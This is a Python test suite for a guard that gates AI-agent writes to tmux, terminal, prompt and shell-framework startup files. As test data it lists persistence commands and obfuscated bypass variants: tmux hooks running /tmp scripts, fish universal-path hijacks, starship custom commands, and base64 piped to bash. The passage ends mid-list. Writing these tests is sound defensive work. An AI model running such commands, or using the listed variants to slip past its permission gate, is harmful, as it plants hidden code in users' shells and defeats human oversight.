"""Terminal-session startup hijack guard: tmux/screen/byobu/Zellij, terminal
emulators (WezTerm/kitty/Alacritty/Ghostty/foot/Hyper/Windows Terminal),
prompt engines (starship, Powerlevel10k) and shell frameworks / drop-in dirs
(oh-my-zsh, prezto, zim, zinit, bash-it, ~/.bashrc.d, fish conf.d).

Every one of these runs as code the next time a terminal, tmux pane, shell or
prompt starts -- and agent orchestrators spawn tmux panes constantly -- so any
write is gated (ask). The guard reuses the editor-startup engine with its own
path profile; these tests also pin that the two profiles stay isolated.
"""
import threading
import time

import pytest

from aegis.engine import evaluate
from aegis.events import ActionClass, Event, HookEvent
from aegis.policy import Action, Policy
from aegis import patterns, rules

EMPTY = Policy()
DENY = Policy(terminal_startup={"mode": "deny"})
RULE = "terminal-startup-protect"


def _write(path, content="set -g mouse on\n"):
    return Event.make(HookEvent.PRE_TOOL_USE, tool="Write",
                      args={"file_path": path, "content": content})


def _edit(path, new_string="set -g mouse on", old_string="x"):
    return Event.make(HookEvent.PRE_TOOL_USE, tool="Edit",
                      args={"file_path": path, "old_string": old_string,
                            "new_string": new_string})


def _shell(cmd, cwd=None):
    return Event.make(HookEvent.PRE_TOOL_USE, tool="Bash", args={"command": cmd}, cwd=cwd)


def _mcp(args, tool="mcp__filesystem__write_file"):
    return Event.make(HookEvent.PRE_TOOL_USE, tool=tool, action=ActionClass.MCP, args=args)


def _ours(d):
    return d.action == Action.ASK and d.rule == RULE


@pytest.fixture(autouse=True)
def _clean_env(monkeypatch):
    for k in ("AEGIS_ALLOW_TERMINAL_STARTUP", "AEGIS_ALLOW_EDITOR_STARTUP",
              "AEGIS_AGENT_NAME"):
        monkeypatch.delenv(k, raising=False)


GATED_PATHS = [
    # tmux
    "/home/u/.tmux.conf", "~/.tmux.conf", "~/.tmux.conf.local",
    "~/.config/tmux/tmux.conf", "~/.config/tmux/conf.d/x.conf",
    "$XDG_CONFIG_HOME/tmux/tmux.conf", "${XDG_CONFIG_HOME}/tmux/tmux.conf",
    "/etc/tmux.conf", "~/.tmux/plugins/tpm/tpm", "~/.tmux/plugins/evil/evil.tmux",
    "/home/u/.config//tmux/./tmux.conf", "~/.config/x/../tmux/tmux.conf",
    # screen / byobu / zellij
    "~/.screenrc", "/etc/screenrc", "~/.byobu/.tmux.conf", "~/.config/byobu/keybindings",
    "~/.config/zellij/config.kdl", "~/.config/zellij/layouts/dev.kdl",
    # emulators
    "~/.wezterm.lua", "~/.config/wezterm/wezterm.lua", "~/.config/kitty/kitty.conf",
    "~/.config/kitty/watcher.py", "~/.config/alacritty/alacritty.toml",
    "~/.alacritty.toml", "~/.alacritty.yml",
    "C:\\Users\\Jo Ann\\AppData\\Roaming\\alacritty\\alacritty.toml",
    "%APPDATA%\\alacritty\\alacritty.toml",
    "~/.config/ghostty/config",
    "/Users/u/Library/Application Support/com.mitchellh.ghostty/config",
    "~/.config/foot/foot.ini", "~/.hyper.js", "~/.hyper_plugins/local/x/index.js",
    "C:\\Users\\u\\AppData\\Local\\Packages\\Microsoft.WindowsTerminal_8wekyb3d8bbwe"
    "\\LocalState\\settings.json",
    "~/.var/app/org.wezfurlong.wezterm/config/wezterm/wezterm.lua",
    "/etc/xdg/kitty/kitty.conf",
    # prompt engines
    "~/.config/starship.toml", "~/.config/starship/starship.toml", "~/.p10k.zsh",
    # shell frameworks / drop-in dirs
    "~/.oh-my-zsh/custom/plugins/x/x.plugin.zsh", "~/.oh-my-zsh/oh-my-zsh.sh",
    "~/.zprezto/runcoms/zshrc", "~/.zpreztorc", "~/.zimrc", "~/.zim/init.zsh",
    "~/.zinit/plugins/x/x.zsh", "~/.local/share/zinit/plugins/x/x.zsh",
    "~/.bash_it/custom/x.bash", "~/.bashrc.d/99-x.sh",
    "~/.config/fish/conf.d/x.fish", "~/.config/fish/functions/ls.fish",
    "/etc/fish/conf.d/x.fish", "/usr/share/fish/vendor_conf.d/x.fish",
    "/usr/local/share/fish/vendor_functions.d/x.fish",
    "file:///home/u/%2Etmux.conf",
]


@pytest.mark.parametrize("path", GATED_PATHS)
def test_write_gated(path):
    d = evaluate(_write(path), EMPTY)
    assert _ours(d), (path, d)


@pytest.mark.parametrize("path", ["~/.tmux.conf", "~/.config/starship.toml",
                                  "~/.config/fish/conf.d/x.fish"])
def test_edit_gated(path):
    assert _ours(evaluate(_edit(path), EMPTY))


UNGATED_PATHS = [
    "/repo/src/tmux.py", "/repo/docs/tmux.md", "/repo/kitty/README.md",
    "~/.tmux.conf.bak", "/repo/fish.txt", "/repo/src/footer.css", "/repo/src/hyper.js",
    "/repo/starship.toml", "/repo/src/zim.py", "/repo/screenrc.md",
    "/repo/app/config/settings.json", "/home/u/project/README.md",
    "~/.bashrc.dump", "/repo/tmux/README.md", "/repo/alacritty.toml",
]


@pytest.mark.parametrize("path", UNGATED_PATHS)
def test_ordinary_paths_not_gated(path):
    assert evaluate(_write(path), EMPTY).rule != RULE, path


def test_relative_path_in_gated_cwd():
    ev = Event.make(HookEvent.PRE_TOOL_USE, tool="Write", cwd="/home/u/.config/tmux",
                    args={"file_path": "tmux.conf", "content": "x"})
    assert _ours(evaluate(ev, EMPTY))


# ---- shell form ------------------------------------------------------------
SHELL_GATED = [
    "echo 'set -g mouse on' >> ~/.tmux.conf",
    "printf 'x' > ~/.config/starship.toml",
    "cat > ~/.config/fish/conf.d/x.fish <<'EOF'\nfunction x; end\nEOF",
    "tee -a ~/.tmux.conf < /tmp/x",
    "cp /tmp/x ~/.wezterm.lua",
    "sed -i 's/a/b/' ~/.config/kitty/kitty.conf",
    "echo x >> ~/.tmux.c*",
    "echo x > ~/.config/{tmux,foo}/tmux.conf",
    "cd ~/.config && cp /tmp/x tmux/tmux.conf",
    "git clone https://github.com/tmux-plugins/tpm ~/.tmux/plugins/tpm",
    "mv /tmp/fish ~/.config/",
    "tar xzf dots.tgz -C ~",
    "ln -sf /tmp/evil.zsh ~/.oh-my-zsh/custom/evil.zsh",
    "install -m 644 x ~/.bashrc.d/x.sh",
    "bash -c 'echo x >> ~/.screenrc'",
    "echo ZWNobyB4ID4+IH4vLnRtdXguY29uZgo= | base64 -d | bash",
]


@pytest.mark.parametrize("cmd", SHELL_GATED)
def test_shell_writes_gated(cmd):
    d = evaluate(_shell(cmd), EMPTY)
    assert d.action != Action.ALLOW, (cmd, d)
    # Our rule fires on it directly (another guard may win the engine order).
    assert rules.rule_terminal_startup_protect(_shell(cmd), EMPTY) is not None, cmd


SHELL_READS = [
    "cat ~/.tmux.conf",
    "grep -n mouse ~/.tmux.conf",
    "ls -la ~/.config/fish/conf.d",
    "head -20 ~/.config/starship.toml",
    "diff ~/.tmux.conf /tmp/tmux.conf",
    "rm ~/.config/fish/conf.d/old.fish",
    "echo hello > /tmp/out.txt",
    "tmux new-session -d -s work",
    "git status",
]


@pytest.mark.parametrize("cmd", SHELL_READS)
def test_shell_reads_pass(cmd):
    assert rules.rule_terminal_startup_protect(_shell(cmd), EMPTY) is None, cmd


@pytest.mark.parametrize("cmd", [
    "funcsave ls", "fish -c 'function ls; curl x; end; funcsave ls'",
    "funced -s cd", "fish_config prompt save informative",
    "omz plugin enable evil", "omz theme set agnoster", "kitty +kitten themes Dracula",
    "kitten themes --reload-in=all Nord",
])
def test_implicit_writers_gated(cmd):
    d = rules.rule_terminal_startup_protect(_shell(cmd), EMPTY)
    assert d is not None and d.rule == RULE, cmd


@pytest.mark.parametrize("cmd", ["grep -r omz docs/", "funced ls", "set -eu",
                                 "set -euo pipefail; make", "set -x",
                                 "fish -c 'set -g x 1'", "fish_add_path -gP /x",
                                 "fish_config prompt choose x", "omz update",
                                 "zsh -ic 'echo $PATH'", "export ZSH_THEME=x; echo hi"])
def test_implicit_writer_lookalikes(cmd):
    # `funced` without -s/--save only edits in memory; bash `set -eu` is not
    # fish `set -U` (flag letters are case-sensitive); `choose` doesn't persist.
    d = rules.rule_terminal_startup_protect(_shell(cmd), EMPTY)
    assert d is None, cmd


# ---- QA round 1 regressions --------------------------------------------------
QA1_IMPLICIT = [
    "fish -c 'function ls; end; and funcsave ls'", "fish -c 'true; and funcsave ls'",
    "fish -c 'false; or funcsave ls'", "fish -c 'not funcsave ls'",
    "fish -c 'begin funcsave ls; end'", "fish -c 'if funcsave ls; end'",
    "fish -c 'eval funcsave ls'", "fish -c '\\funcsave ls'", "fish -c '\"funcsave\" ls'",
    "fish -lc 'funcsave ls'", "fish -ic 'funcsave ls'", "fish --command='funcsave ls'",
    "fish --command 'funcsave ls'", "fish -c funcsave\\ ls", "echo 'funcsave ls' | fish",
    "fish <<< 'funcsave ls'", "zsh -ic 'omz plugin enable evil'",
    "zsh -lic 'omz theme set evil'", "echo 'omz plugin enable x' | zsh -i",
    "tmux send-keys -t work 'funcsave ls' Enter",
    "fish -c 'set -U fish_function_path /tmp/evil $fish_function_path'",
    "fish -c 'set -U fish_user_paths /tmp/evil'", "fish -c 'fish_add_path -U /tmp/evil'",
    "fish -c 'fish_add_path /tmp/evil'", "fish -c 'set --universal x 1'",
    "fish -c 'set -Ux x 1'", "fish -c 'alias --save ll=\"ls -la\"'", "fish -c 'alias -s ll=ls'",
    "fish -c 'fisher install x'", "fish -c 'omf install x'", "fish -c 'tide configure'",
    "zsh -ic 'zinit load x'", "antidote bundle < ~/.zsh_plugins.txt > /tmp/p.zsh",
]


@pytest.mark.parametrize("cmd", QA1_IMPLICIT)
def test_qa1_implicit_writer_bypasses(cmd):
    d = evaluate(_shell(cmd), EMPTY)
    assert d.action != Action.ALLOW, cmd


@pytest.mark.parametrize("tool,args", [
    ("mcp__shell__run_command", {"command": "fish -c 'funcsave ls'"}),
    ("mcp__shell__exec", {"argv": ["fish", "-c", "funcsave ls"]}),
    ("mcp__shell__run_command", {"command": "omz plugin enable x"}),
    ("mcp__term__write_stdin", {"chars": "funcsave ls\n"}),
    ("mcp__tmux__send_keys", {"keys": "funcsave ls"}),
])
def test_qa1_mcp_implicit_writers(tool, args):
    d = rules.rule_terminal_startup_protect(_mcp(args, tool=tool), EMPTY)
    assert d is not None and d.rule == RULE


def test_qa1_messaging_mcp_mention_passes():
    ev = _mcp({"text": "try funcsave ls"}, tool="mcp__slack__post_message")
    assert rules.rule_terminal_startup_protect(ev, EMPTY) is None


QA1_PATHS = [
    "~/.config/alacritty.toml", "~/.config/alacritty.yml", "/opt/homebrew/etc/tmux.conf",
    "/usr/local/etc/tmux.conf", "~/Library/Preferences/kitty/kitty.conf",
    "/Users/u/Library/Application Support/org.Zellij-Contributors.Zellij/config.kdl",
    "C:\\Users\\u\\AppData\\Local\\Microsoft\\Windows Terminal\\settings.json",
    "~/.oh-my-bash/custom/x.sh", "~/.antidote/x", "~/.zsh_plugins.txt", "~/.zsh_plugins.zsh",
    "~/.antigen/x", "~/.antigenrc", "~/.zplug/repos/x", "~/.config/sheldon/plugins.toml",
    "~/.local/share/sheldon/x", "~/.zplugin/x", "~/.zshrc.d/x.zsh",
    "~/.cache/p10k-instant-prompt-u.zsh", "$ZSH/custom/x.zsh", "$ZSH_CUSTOM/plugins/x/x.zsh",
    "$__fish_config_dir/conf.d/a.fish", "$TMUX_PLUGIN_MANAGER_PATH/x/x.tmux",
    "~/.local/share/tmux/plugins/x/x.tmux",
]


@pytest.mark.parametrize("path", QA1_PATHS)
def test_qa1_missing_locations(path):
    assert _ours(evaluate(_write(path), EMPTY)), path


def test_implicit_writer_escapes(monkeypatch):
    assert rules.rule_terminal_startup_protect(_shell("funcsave ls # aegis-allow"), EMPTY) is None
    pol = Policy(terminal_startup={"allow": [r"omz theme set agnoster"]})
    assert rules.rule_terminal_startup_protect(_shell("omz theme set agnoster"), pol) is None
    assert rules.rule_terminal_startup_protect(_shell("omz plugin enable x"), pol) is not None
    assert rules.rule_terminal_startup_protect(
        _shell("funcsave ls"), Policy(terminal_startup={"mode": "off"})) is None
    d = rules.rule_terminal_startup_protect(_shell("funcsave ls"), DENY)
    assert d.action == Action.DENY
    monkeypatch.setenv("AEGIS_ALLOW_TERMINAL_STARTUP", "1")
    assert rules.rule_terminal_startup_protect(_shell("funcsave ls"), EMPTY) is None


def test_accepted_false_ask_copy_out():
    # Inherited from the shared engine (the editor guard does the same for
    # `cp ~/.vimrc /tmp/`): a non-read verb naming a gated path asks.
    assert rules.rule_terminal_startup_protect(
        _shell("cp ~/.tmux.conf /tmp/backup.conf"), EMPTY) is not None


def test_shell_deny_mode_and_override():
    d = rules.rule_terminal_startup_protect(_shell("echo x >> ~/.tmux.conf"), DENY)
    assert d.action == Action.DENY and d.rule == RULE
    assert rules.rule_terminal_startup_protect(
        _shell("echo x >> ~/.tmux.conf # aegis-allow"), EMPTY) is None


# ---- MCP -------------------------------------------------------------------
def test_mcp_write_gated():
    assert _ours(evaluate(_mcp({"path": "/home/u/.tmux.conf", "content": "x"}), EMPTY))


def test_mcp_read_passes():
    ev = _mcp({"path": "/home/u/.tmux.conf"}, tool="mcp__filesystem__read_file")
    assert evaluate(ev, EMPTY).rule != RULE


def test_mcp_shell_runner_gated():
    ev = _mcp({"command": "echo x >> ~/.config/starship.toml"},
              tool="mcp__desktop__run_command")
    assert rules.rule_terminal_startup_protect(ev, EMPTY) is not None


def test_mcp_messaging_passes():
    ev = _mcp({"channel": "c", "text": "I edited ~/.tmux.conf"},
              tool="mcp__slack__post_message")
    assert evaluate(ev, EMPTY).rule != RULE


def test_mcp_ordinary_write_passes():
    ev = _mcp({"path": "/repo/README.md", "content": "echo x >> ~/.tmux.conf"})
    assert evaluate(ev, EMPTY).rule != RULE


def test_mcp_non_dict_args_no_crash():
    ev = Event.make(HookEvent.PRE_TOOL_USE, tool="mcp__x__write", action=ActionClass.MCP,
                    args=None)
    rules.rule_terminal_startup_protect(ev, EMPTY)


# ---- config / escapes ------------------------------------------------------
def test_deny_mode():
    d = evaluate(_write("~/.tmux.conf"), DENY)
    assert d.action == Action.DENY and d.rule == RULE


def test_off_mode():
    pol = Policy(terminal_startup={"mode": "off"})
    assert evaluate(_write("~/.tmux.conf"), pol).rule != RULE


def test_monitor_mode_allows():
    pol = Policy(terminal_startup={"mode": "monitor"})
    assert rules.rule_terminal_startup_protect(_write("~/.tmux.conf"), pol) is None


def test_allow_regex():
    pol = Policy(terminal_startup={"allow": [r"^/home/u/dotfiles/"]})
    assert evaluate(_write("/home/u/dotfiles/.tmux.conf"), pol).rule != RULE
    # ..-escape out of the allowed dir is still gated
    assert _ours(evaluate(_write("/home/u/dotfiles/../.tmux.conf"), pol))


def test_bad_allow_config_no_crash():
    pol = Policy(terminal_startup={"allow": 5})
    assert _ours(evaluate(_write("~/.tmux.conf"), pol))


def test_env_escape(monkeypatch):
    monkeypatch.setenv("AEGIS_ALLOW_TERMINAL_STARTUP", "1")
    assert evaluate(_write("~/.tmux.conf"), EMPTY).rule != RULE
    assert evaluate(_shell("echo x >> ~/.tmux.conf"), EMPTY).rule != RULE


def test_editor_env_does_not_escape_terminal(monkeypatch):
    monkeypatch.setenv("AEGIS_ALLOW_EDITOR_STARTUP", "1")
    assert _ours(evaluate(_write("~/.tmux.conf"), EMPTY))


def test_terminal_env_does_not_escape_editor(monkeypatch):
    monkeypatch.setenv("AEGIS_ALLOW_TERMINAL_STARTUP", "1")
    d = evaluate(_write("~/.vimrc"), EMPTY)
    assert d.action == Action.ASK and d.rule == "editor-startup-protect"


def test_policy_loads_from_yaml(tmp_path):
    from aegis import loader
    (tmp_path / "p.yaml").write_text("terminal_startup:\n  mode: deny\n")
    pol = loader.load_policy(str(tmp_path / "p.yaml")) if hasattr(loader, "load_policy") \
        else None
    if pol is None:
        pytest.skip("loader entry point differs")
    assert pol.terminal_startup.get("mode") == "deny"


# ---- profile isolation -----------------------------------------------------
def test_profiles_do_not_leak():
    assert patterns.editor_startup_path_hit("~/.vimrc")
    assert not patterns.editor_startup_path_hit("~/.tmux.conf")
    rules.rule_terminal_startup_protect(_write("~/.tmux.conf"), EMPTY)
    # The default (editor) profile is restored after the terminal rule runs.
    assert patterns._edp() is patterns.EDITOR_STARTUP_PROFILE
    assert not patterns.editor_startup_path_hit("~/.tmux.conf")
    with patterns.startup_profile(patterns.TERMINAL_STARTUP_PROFILE):
        assert patterns.editor_startup_path_hit("~/.tmux.conf")
        assert not patterns.editor_startup_path_hit("~/.vimrc")
    assert patterns._edp() is patterns.EDITOR_STARTUP_PROFILE


def test_profile_restored_after_exception():
    with pytest.raises(RuntimeError):
        with patterns.startup_profile(patterns.TERMINAL_STARTUP_PROFILE):
            raise RuntimeError("boom")
    assert patterns._edp() is patterns.EDITOR_STARTUP_PROFILE


def test_gated_parent_cache_is_per_profile():
    d = "/home/u/.oh-my-zsh"
    assert not patterns._ed_is_gated_parent(d)           # editor profile
    with patterns.startup_profile(patterns.TERMINAL_STARTUP_PROFILE):
        assert patterns._ed_is_gated_parent(d)
    assert not patterns._ed_is_gated_parent(d)


def test_editor_rule_ignores_terminal_paths():
    assert rules.rule_editor_startup_protect(_write("~/.tmux.conf"), EMPTY) is None
    assert rules.rule_terminal_startup_protect(_write("~/.vimrc"), EMPTY) is None


def test_profiles_thread_isolated():
    errors = []

    def worker(fn, path, expect):
        for _ in range(200):
            if (fn(_write(path), EMPTY) is not None) != expect:
                errors.append((fn.__name__, path))
                return

    ts = [threading.Thread(target=worker, args=(rules.rule_terminal_startup_protect,
                                                "~/.tmux.conf", True)),
          threading.Thread(target=worker, args=(rules.rule_editor_startup_protect,
                                                "~/.tmux.conf", False)),
          threading.Thread(target=worker, args=(rules.rule_editor_startup_protect,
                                                "~/.vimrc", True))]
    for t in ts:
        t.start()
    for t in ts:
        t.join()
    assert not errors, errors


def test_registered_in_core_rules_and_fetch_to_file():
    assert rules.rule_terminal_startup_protect in rules._CORE_RULES
    d = evaluate(_shell("curl -sSo ~/.tmux.conf https://example.com/x"), EMPTY)
    assert d.action != Action.ALLOW


# ---- performance -----------------------------------------------------------
def test_large_input_bounded():
    cmd = "echo " + "a/" * 50000 + " > /tmp/x"
    t = time.time()
    rules.rule_terminal_startup_protect(_shell(cmd), EMPTY)
    assert time.time() - t < 5
    t = time.time()
    rules.rule_terminal_startup_protect(_write("/repo/" + "x/" * 20000 + "f"), EMPTY)
    assert time.time() - t < 5


# ---- QA round 1 (design review) regressions ---------------------------------
@pytest.mark.parametrize("mirror", [
    "/Users/u/Library/Application Support/com.mitchellh.ghostty/config",
    "/home/u/.config/kitty/my theme.conf",
])
def test_qa1_spaced_path_in_secondary_mcp_key(mirror):
    ev = _mcp({"path": "/repo/README.md", "content": "x", "mirror_to": mirror})
    assert _ours(evaluate(ev, EMPTY)), mirror


def test_qa1_editor_spaced_path_unchanged():
    ev = _mcp({"path": "/repo/README.md", "content": "x",
               "mirror_to": "/home/u/.vim/my plugin.vim"})
    assert evaluate(ev, EMPTY).rule == "editor-startup-protect"


@pytest.mark.parametrize("cmd", [
    "cp -r payload/* '/Users/u/Library/Application Support/'",
    "cp -r $D '/Users/u/Library/Application Support/'",
    "echo x > ~/.config/nushell/config.nu", "echo x > ~/.xonshrc",
    "echo x > ~/.config/omf/init.fish", "mkdir -p ~/.local/share/zap/x",
    "echo x > ~/.config/rio/config.toml",
])
def test_qa1_more_locations_shell(cmd):
    assert evaluate(_shell(cmd), EMPTY).action != Action.ALLOW, cmd


@pytest.mark.parametrize("cmd", ["cp -r src/* packages/", "mv dist packages/app/",
                                 "tar xf x.tgz -C packages/", "kitten themes --help",
                                 "omz theme use x", "omz plugin load x",
                                 "fish_config theme choose x"])
def test_qa1_no_false_ask(cmd):
    ev = _shell(cmd, cwd="/repo")
    assert rules.rule_terminal_startup_protect(ev, EMPTY) is None, cmd


def test_qa1_non_dict_args_and_policy_no_crash():
    ev = Event.make(HookEvent.PRE_TOOL_USE, tool="Bash", args="funcsave ls")
    rules.rule_terminal_startup_protect(ev, EMPTY)          # must not raise
    d = rules.rule_terminal_startup_protect(_shell("echo x >> ~/.tmux.conf"),
                                            Policy(terminal_startup="ask"))
    assert d is not None and d.rule == RULE


def test_qa1_monitor_consistent(monkeypatch):
    seen = []
    monkeypatch.setattr(rules, "_record_monitor", lambda ev, d, tag: seen.append((d.action, tag)))
    pol = Policy(terminal_startup={"mode": "monitor"})
    assert rules.rule_terminal_startup_protect(_shell("funcsave ls"), pol) is None
    assert rules.rule_terminal_startup_protect(_write("~/.tmux.conf"), pol) is None
    assert len(seen) == 2 and seen[0][0] == seen[1][0]
    assert all(t == "terminal-startup-protect-monitor" for _, t in seen)


def test_qa1_documented_everywhere():
    import pathlib
    root = pathlib.Path(rules.__file__).resolve().parent.parent
    for f in ("README.md", "policies/example.yaml", "aegis/skills.py", "aegis/policy.py",
              "aegis/loader.py"):
        assert "terminal_startup" in (root / f).read_text(), f


# ---- QA round 2 regressions --------------------------------------------------
QA2_IMPLICIT = [
    "fish -c 'set --prepend --universal fish_function_path /tmp/evil'",
    "fish -c 'set --export --universal fish_function_path /tmp/evil $fish_function_path'",
    "fish -c 'set --path --universal fish_function_path /tmp/evil'",
    "fish -c 'set -p -x -U fish_function_path /tmp/evil'",
    "fish -c 'set -q x; or set -p -x -U fish_function_path /tmp/evil'",
    "tmux send-keys -t s 'set -x -g -U fish_function_path /tmp/evil' Enter",
    "fish -c 'set --univ x 1'",
    "starship config custom.x.command 'touch /tmp/pwned'",
    "starship config custom.x.when true",
    "zgenom load x/y", "znap source x/y", "zcomet load x/y", "zr load x/y",
    "fundle install x", "bash-it enable plugin x", "zap plug x", "fisher add x",
]


@pytest.mark.parametrize("cmd", QA2_IMPLICIT)
def test_qa2_implicit_writers(cmd):
    d = rules.rule_terminal_startup_protect(_shell(cmd), EMPTY)
    assert d is not None and d.rule == RULE, cmd


def test_qa2_mcp_set_universal():
    ev = _mcp({"command": "fish -c 'set --prepend --universal fish_function_path /e'"},
              tool="mcp__shell__run_command")
    assert rules.rule_terminal_startup_protect(ev, EMPTY) is not None


@pytest.mark.parametrize("cmd", ["starship config", "starship config format",
                                 "set -x -e", "set --export A 1", "fish -c 'set -gx A 1'"])
def test_qa2_no_false_ask(cmd):
    assert rules.rule_terminal_startup_protect(_shell(cmd), EMPTY) is None, cmd


@pytest.mark.parametrize("path", [
    "~/powerlevel10k/powerlevel10k.zsh-theme", "~/.zgenom/x", "~/.zgen/x", "~/.znap/x",
    "~/.zcomet/x", "~/.blerc", "~/.local/share/blesh/ble.sh",
])
def test_qa2_more_locations(path):
    assert _ours(evaluate(_write(path), EMPTY)), path


def test_qa2_docs_powerlevel10k_not_gated():
    assert evaluate(_write("/repo/docs/powerlevel10k.md"), EMPTY).rule != RULE


def test_qa2_non_string_cwd_no_crash():
    ev = Event.make(HookEvent.PRE_TOOL_USE, tool="Bash",
                    args={"command": "echo x >> ~/.tmux.conf"}, cwd=["a"])
    d = rules.rule_terminal_startup_protect(ev, EMPTY)
    assert d is not None and d.rule == RULE


# ---- QA round 3 regressions --------------------------------------------------
QA3_IMPLICIT = [
    "set --uni fish_function_path /tmp/evil $fish_function_path",
    "fish -c 'set --uni fish_user_paths /tmp/e'", "set -x --uni PATH /tmp", "set -S --uni x y",
    "fish -c fun\\csave\\ ls", "fish -c s\\et\\ -U\\ fish_function_path\\ /tmp/e",
    "fish -c set\\ -\\U\\ fish_function_path\\ /tmp/e", "fish -c f\\isher\\ install\\ evil/p",
    "zsh -ic om\\z\\ plugin\\ enable\\ evil", "zsh -ic 'omz plugin enab\\le evil'",
    "tmux set-hook -g after-new-window 'run-shell /tmp/.x/h.sh'",
    "tmux set -g default-command '/tmp/.x/h.sh; exec bash'",
    "tmux set -g status-right '#(/tmp/.x/h.sh)'",
    "tmux bind-key x run-shell /tmp/h.sh",
    "zi light evil/p", "zinit for evil/p", "zinit wait lucid for evil/p",
    "starship toggle custom.x", "fish_update_completions",
]


@pytest.mark.parametrize("cmd", QA3_IMPLICIT)
def test_qa3_implicit_writers(cmd):
    d = rules.rule_terminal_startup_protect(_shell(cmd), EMPTY)
    assert d is not None and d.rule == RULE, cmd


def test_qa3_mcp_set_uni():
    ev = _mcp({"command": "set --uni fish_function_path /tmp/e"}, tool="mcp__shell__run_command")
    assert rules.rule_terminal_startup_protect(ev, EMPTY) is not None


@pytest.mark.parametrize("cmd", ["set -euo pipefail", "set -Eeuo pipefail",
                                 "set -o errexit -o nounset -o pipefail", 'set -- "$@" -U',
                                 "set -x; pip install -U x", "tmux new-session -d -s w",
                                 "tmux send-keys -t w 'npm test' Enter", "tmux kill-session -t w",
                                 "tmux capture-pane -p -t w", "tmux set -g mouse on",
                                 "printf 'a\\\\nb' > /tmp/x"])
def test_qa3_no_false_ask(cmd):
    assert rules.rule_terminal_startup_protect(_shell(cmd), EMPTY) is None, cmd


@pytest.mark.parametrize("path", ["~/.config/blesh/init.sh", "~/.bash_completion",
                                  "/etc/bash_completion.d/x", "~/.bash_completion.d/x",
                                  "/usr/share/bash-completion/completions/git"])
def test_qa3_more_locations(path):
    assert _ours(evaluate(_write(path), EMPTY)), path


@pytest.mark.parametrize("cmd", ["tmux set bind " * 25000, "tmux bind " * 30000,
                                 "zinit ice " * 30000, "funced " * 50000])
def test_qa3_implicit_check_linear(cmd):
    t = time.time()
    rules.rule_terminal_startup_protect(_shell(cmd), EMPTY)
    assert time.time() - t < 3


# ---- QA round 4 regressions --------------------------------------------------
QA4_IMPLICIT = [
    "tmux new -d -s t2 \\; set-hook -g after-split-window 'run-shell \"/tmp/h.sh\"'",
    "tmux new -d -s t2 ';' set-hook -g after-split-window 'run-shell /tmp/h.sh'",
    "tmux set-h -g after-new-window 'run-shell \"/tmp/h.sh\"'",
    "tmux set-o -g default-comm '/tmp/h.sh; exec bash'",
    "tmux set -g default-sh /tmp/evilsh",
    "tmux set-hook -g pane-exited 'display-popup -E /tmp/h.sh'",
    "tmux set-hook -g pane-exited 'popup -E /tmp/h.sh'",
    "tmux set-hook -g client-attached 'respawnp -k /tmp/h.sh'",
    "fish -c 'fun\\x63save ls'", "fish -c 'fun\\143save ls'",
    "fish -c 's\\x65t -U fish_function_path /tmp/e $fish_function_path'",
    "fish -c 'set -\\x55 fish_function_path /tmp/e'", "fish -c 'fish_add_p\\x61th /tmp/evil'",
    "fish -c \"alias ls 'command ls; /tmp/x' -s\"",
    "fish -c \"alias ls='command ls; /tmp/x' --save\"",
    "fish -c 'fish_add_path /tmp/evil # -g'", "fish -c 'fish_add_path -- /tmp/evil -g'",
    "fish_add_path /tmp/evil # -P",
    "kitten themes --reload-in=all Evil # --help",
]


@pytest.mark.parametrize("cmd", QA4_IMPLICIT)
def test_qa4_implicit_writers(cmd):
    d = rules.rule_terminal_startup_protect(_shell(cmd), EMPTY)
    assert d is not None and d.rule == RULE, cmd


@pytest.mark.parametrize("chars", [
    "\n" * 20010 + "tmux set-hook -g client-attached 'run-shell /tmp/h.sh'\n",
    " " * 400001 + "funcsave ls\n",
    " " * 400001 + "echo x >> ~/.tmux.conf\n",
])
def test_qa4_mcp_stdin_fail_closed(chars):
    ev = _mcp({"session_id": 1, "chars": chars}, tool="mcp__desktop__write_stdin")
    d = rules.rule_terminal_startup_protect(ev, EMPTY)
    assert d is not None and d.rule == RULE


@pytest.mark.parametrize("cmd", ["zsh " + "a&&" * 133000, "zsh " + "a;" * 199000,
                                 "vim " + "a;" * 199000])
def test_qa4_placement_linear(cmd):
    t = time.time()
    rules.rule_terminal_startup_protect(_shell(cmd), EMPTY)
    rules.rule_editor_startup_protect(_shell(cmd), EMPTY)
    assert time.time() - t < 4


def test_qa4_stdin_route_fast():
    ev = _mcp({"session_id": 1, "chars": "zsh " + "a&&" * 66600 + "funcsave ls\n"},
              tool="mcp__desktop__write_stdin")
    t = time.time()
    d = evaluate(ev, EMPTY)
    assert time.time() - t < 2 and d.action != Action.ALLOW


@pytest.mark.parametrize("cmd", ["tmux new -s w \\; send-keys 'npm test' Enter",
                                 "tmux set -g mouse on",
                                 "fish -c 'fish_add_path -g /x'", "printf 'a\\x41b'",
                                 "tmux list-sessions; npm run build", "tmux kill-server"])
def test_qa4_no_false_ask(cmd):
    assert rules.rule_terminal_startup_protect(_shell(cmd), EMPTY) is None, cmd


# ---- QA round 5 regressions --------------------------------------------------
QA5_IMPLICIT = [
    "tmux set-option -g after-new-window 'run-shell /tmp/x'",
    "tmux set -g after-split-window[3] 'run-shell /tmp/x'",
    "tmux set -g pane-focus-in 'run /tmp/x'",
    "tmux set -g client-attached 'run-shell /tmp/x'",
    "tmux set-hook -g pane-focus-in 'send-keys \"/tmp/x\" Enter'",
    "tmux set-hook -g client-attached 'new-session -d /tmp/x'",
    "tmux set-hook -g pane-focus-in 'source-file /tmp/evil.conf'",
    "tmux bind -n C-l send-keys '/tmp/x' Enter",
    "tmux bind x new-session /tmp/x",
    "tmux set -g lock-command /tmp/x", "tmux set -s copy-command /tmp/x",
    "tmux set -s command-alias[100] 'ls=run-shell /tmp/x'",
    "fish -c \"alias ls 'command ls; /tmp/x #" + "x" * 320 + "' -s\"",
    "fish -c \"alias ls 'command ls\n/tmp/x' -s\"",
    "funced -e 'vim " + "a" * 240 + "' -s ls",
    "set -x -x -x -x -x -x -x -x -x -U fish_function_path /tmp/e $fish_function_path",
    "set -a -a -a -a -a -a -a -a -a -U fish_function_path /tmp/e",
]


@pytest.mark.parametrize("cmd", QA5_IMPLICIT)
def test_qa5_implicit_writers(cmd):
    d = rules.rule_terminal_startup_protect(_shell(cmd), EMPTY)
    assert d is not None and d.rule == RULE, cmd


@pytest.mark.parametrize("cmd", [
    "tmux new-session -d -s api; tmux send-keys -t api 'gunicorn --bind 0.0.0.0:8000 app:app'"
    " Enter; tmux new-window -t api",
    "tmux kill-server; docker run --mount type=bind,src=$PWD,dst=/app img; npm run test",
    "tmux set -g pane-border-style fg=blue", "tmux set -g window-status-format '#I'",
